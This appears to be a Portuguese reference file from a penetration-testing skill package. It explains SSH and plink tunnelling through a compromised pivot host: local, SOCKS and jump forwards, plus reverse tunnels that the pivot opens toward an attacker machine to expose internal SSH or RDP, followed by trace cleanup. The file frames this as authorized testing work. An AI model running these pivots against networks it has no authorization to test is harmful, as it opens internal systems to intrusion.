# Túneis por SSH e plink

Serve ao passo 5 do `SKILL.md` quando há SSH. Opções comuns: `-N` não executa comando remoto; `-f` vai para segundo plano depois de autenticar; `-o ServerAliveInterval=30 -o ExitOnForwardFailure=yes` mantém vivo e falha cedo se a porta não abrir.

Toda autenticação no pivô com credencial obtida (não fornecida pelo cliente) é uma tentativa: some ao saldo do `log.md`.

## Local (`-L`): um serviço

Serviço em **loopback do próprio pivô** (o caso da porta que só aparece no `ss -tlnp` de dentro):

```bash
ssh -N -L 127.0.0.1:8080:127.0.0.1:8080 <user>@<pivo>
# na máquina de ataque: curl http://127.0.0.1:8080/
```

O segundo `127.0.0.1` é resolvido no pivô. Se a porta local estiver ocupada, troque só a primeira (`-L 127.0.0.1:18080:127.0.0.1:8080`).

Serviço em outro host que o pivô alcança:

```bash
ssh -N -L 127.0.0.1:13306:<ip_interno>:3306 <user>@<pivo>
```

Fechar: encerrar o processo `ssh` (ou `ssh -O exit` se usou `ControlMaster`). Nada fica no pivô além da entrada de log de autenticação.

Não use `-g` nem `0.0.0.0` no lado local: abririam o serviço interno do cliente para a sua rede.

## Dinâmico (`-D`): SOCKS

```bash
ssh -N -D 127.0.0.1:1080 <user>@<pivo>
```

```
# /etc/proxychains4.conf, ao fim (ou um arquivo próprio com `proxychains4 -f <arquivo>`)
[ProxyList]
socks5 127.0.0.1 1080
```

Um arquivo de configuração próprio do engajamento evita editar o do sistema e esquecer a linha lá.

## Salto (`-J`): sessão num host interno

```bash
ssh -J <user>@<pivo> <user_interno>@<ip_interno>
```

Não abre porta em lugar nenhum. A autenticação no host interno é reúso de credencial: gate e saldo de `post-exploitation`.

## Reverso (`-R`): o pivô só sai

O pivô inicia a conexão para a máquina de ataque. Prepare antes, na máquina de ataque, um usuário só para isso:

```bash
sudo useradd -m -s /usr/sbin/nologin pt-tunel
sudo install -d -m 700 -o pt-tunel -g pt-tunel ~pt-tunel/.ssh
# depois de gerar a chave no pivô (abaixo), cole a pública com as restrições:
echo 'restrict,port-forwarding,permitlisten="127.0.0.1:2222" ssh-ed25519 AAAA… pt-<id>' | sudo tee ~pt-tunel/.ssh/authorized_keys
```

No pivô:

```bash
ssh-keygen -t ed25519 -N '' -f /dev/shm/pt-<id>-key -C pt-<id>
ssh -N -i /dev/shm/pt-<id>-key -o UserKnownHostsFile=/dev/shm/pt-<id>-kh -o StrictHostKeyChecking=accept-new \
    -R 127.0.0.1:2222:<ip_interno>:22 pt-tunel@<ip_da_maquina_de_ataque>
```

- `restrict` desliga shell, agente, X11 e PTY; `port-forwarding` religa só o encaminhamento; `permitlisten` limita qual porta o pivô pode abrir do seu lado.
- A porta `2222` abre em `127.0.0.1` da máquina de ataque. Para SOCKS reverso: `-R 127.0.0.1:1080` (sem destino) e `permitlisten="127.0.0.1:1080"`.
- `UserKnownHostsFile` próprio evita gravar a chave da máquina de ataque no `known_hosts` do usuário do pivô.

Fechar e remover:

```bash
# no pivô:
pkill -f 'pt-<id>-key'; rm /dev/shm/pt-<id>-key /dev/shm/pt-<id>-key.pub /dev/shm/pt-<id>-kh
# na máquina de ataque:
sudo userdel -r pt-tunel
```

O servidor SSH da máquina de ataque fica exposto ao pivô enquanto durar: se ele não roda normalmente, pare-o ao fim.

## plink.exe (pivô Windows sem OpenSSH)

Windows 10 1809 e Server 2019 em diante trazem `ssh.exe`; confira com `where ssh` antes de enviar o `plink.exe`. Com `ssh.exe`, valem os comandos acima.

```cmd
:: chave gerada na máquina de ataque para o usuário pt-tunel, convertida para .ppk e enviada ao pivô
plink.exe -batch -N -i C:\Users\Public\pt-<id>\pt.ppk -hostkey "<fingerprint SHA256 da máquina de ataque>" ^
  -R 127.0.0.1:3389:<ip_interno>:3389 pt-tunel@<ip_da_maquina_de_ataque>
```

- O `permitlisten` da chave em `authorized_keys` precisa nomear a porta deste `-R` (aqui `127.0.0.1:3389`), senão o servidor recusa o encaminhamento.
- `-hostkey` fixa a chave esperada do servidor; aceitar qualquer chave com `echo y |` deixa o túnel sujeito a interceptação.
- Sem `-pw`: senha em linha de comando aparece na lista de processos e no histórico do pivô.
- Remover: encerrar o processo (`taskkill /im plink.exe /f`), `rmdir /s /q C:\Users\Public\pt-<id>`, e `userdel` na máquina de ataque. O PuTTY grava chaves de host em `HKCU\Software\SimonTatham\PuTTY\SshHostKeys`; com `-hostkey` e `-batch` isso não deveria acontecer, confira e apague se existir.
